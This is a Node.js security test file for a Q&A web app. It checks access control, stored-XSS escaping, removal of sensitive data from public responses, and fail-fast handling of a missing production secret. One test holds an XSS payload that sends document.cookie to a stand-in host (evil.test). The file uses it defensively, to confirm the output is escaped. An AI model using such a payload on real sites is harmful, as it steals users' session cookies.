const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const http = require('http');
const { createQaServer, loadRuntimeSecret } = require('../src/qaSecureApp');

function requestJson(port, method, path, body = undefined, token = undefined) {
  return new Promise((resolve, reject) => {
    const payload = body === undefined ? undefined : JSON.stringify(body);
    const headers = {};
    if (payload) headers['Content-Type'] = 'application/json';
    if (token) headers.Authorization = `Bearer ${token}`;

    const req = http.request(
      { hostname: '127.0.0.1', port, path, method, headers },
      (res) => {
        let raw = '';
        res.on('data', (c) => {
          raw += c;
        });
        res.on('end', () => {
          resolve({
            status: res.statusCode,
            body: raw ? JSON.parse(raw) : null,
          });
        });
      }
    );
    req.on('error', reject);
    if (payload) req.write(payload);
    req.end();
  });
}

async function withServer(hardened, fn) {
  const { server, signDemoToken } = createQaServer({ hardened });
  server.listen(0, '127.0.0.1');
  await new Promise((resolve) => server.once('listening', resolve));
  try {
    await fn({ port: server.address().port, signDemoToken });
  } finally {
    await new Promise((resolve) => server.close(resolve));
  }
}

describe('Community Q&A Security Review — Vulnerability & Fix Verification', () => {
  it('1. Broken Access Control: blocks non-author accepting answers and non-moderator hiding posts', async () => {
    // Vulnerable mode: Bob can accept his own answer on Alice's question
    await withServer(false, async ({ port, signDemoToken }) => {
      const bobToken = signDemoToken('usr-bob');
      const vulnRes = await requestJson(
        port,
        'POST',
        '/api/questions/q-1/accept',
        { answerId: 'a-101' },
        bobToken
      );
      assert.equal(vulnRes.status, 200);
    });

    // Hardened mode: Bob is blocked with 403; Alice (author) succeeds; Bob cannot hide posts
    await withServer(true, async ({ port, signDemoToken }) => {
      const aliceToken = signDemoToken('usr-alice');
      const bobToken = signDemoToken('usr-bob');
      const modToken = signDemoToken('usr-mod');

      const bobAccept = await requestJson(
        port,
        'POST',
        '/api/questions/q-1/accept',
        { answerId: 'a-101' },
        bobToken
      );
      assert.equal(bobAccept.status, 403);
      assert.equal(bobAccept.body.error, 'FORBIDDEN_NOT_AUTHOR');

      const aliceAccept = await requestJson(
        port,
        'POST',
        '/api/questions/q-1/accept',
        { answerId: 'a-101' },
        aliceToken
      );
      assert.equal(aliceAccept.status, 200);

      const bobHide = await requestJson(port, 'PATCH', '/api/questions/q-1/hide', {}, bobToken);
      assert.equal(bobHide.status, 403);
      assert.equal(bobHide.body.error, 'FORBIDDEN_ROLE');

      const modHide = await requestJson(port, 'PATCH', '/api/questions/q-1/hide', {}, modToken);
      assert.equal(modHide.status, 200);
    });
  });

  it('2. Injection / Stored XSS: escapes HTML script payloads in answer bodies', async () => {
    await withServer(true, async ({ port, signDemoToken }) => {
      const bobToken = signDemoToken('usr-bob');
      const xssPayload = '<script>fetch("https://evil.test?c="+document.cookie)</script>';

      const createRes = await requestJson(
        port,
        'POST',
        '/api/questions/q-1/answers',
        { body: xssPayload },
        bobToken
      );
      assert.equal(createRes.status, 201);
      assert.ok(!createRes.body.data.body.includes('<script>'));
      assert.ok(createRes.body.data.body.includes('&lt;script&gt;'));
    });
  });

  it('3. Sensitive-Data Exposure: strips passwordHash, email, and flaggedBy from public responses', async () => {
    // Vulnerable mode leaks sensitive fields
    await withServer(false, async ({ port }) => {
      const res = await requestJson(port, 'GET', '/api/questions/q-1');
      assert.ok(res.body.data.author.passwordHash);
      assert.equal(res.body.data.flaggedBy, 'usr-bob');
    });

    // Hardened mode strips passwordHash, email, and flaggedBy for public viewers
    await withServer(true, async ({ port, signDemoToken }) => {
      const publicRes = await requestJson(port, 'GET', '/api/questions/q-1');
      assert.equal(publicRes.body.data.authorHandle, 'alice_dev');
      assert.equal(publicRes.body.data.author, undefined);
      assert.equal(publicRes.body.data.flaggedBy, undefined);

      // Moderators can see flaggedBy for review without exposing passwordHash
      const modRes = await requestJson(
        port,
        'GET',
        '/api/questions/q-1',
        undefined,
        signDemoToken('usr-mod')
      );
      assert.equal(modRes.body.data.flaggedBy, 'usr-bob');
    });
  });

  it('4. Secrets Handling: fails fast in production if QA_SESSION_SECRET is missing', () => {
    const prevEnv = process.env.NODE_ENV;
    const prevSecret = process.env.QA_SESSION_SECRET;
    try {
      process.env.NODE_ENV = 'production';
      delete process.env.QA_SESSION_SECRET;
      assert.throws(() => loadRuntimeSecret(), /QA_SESSION_SECRET must be set in production/);
    } finally {
      process.env.NODE_ENV = prevEnv;
      if (prevSecret !== undefined) process.env.QA_SESSION_SECRET = prevSecret;
    }
  });
});
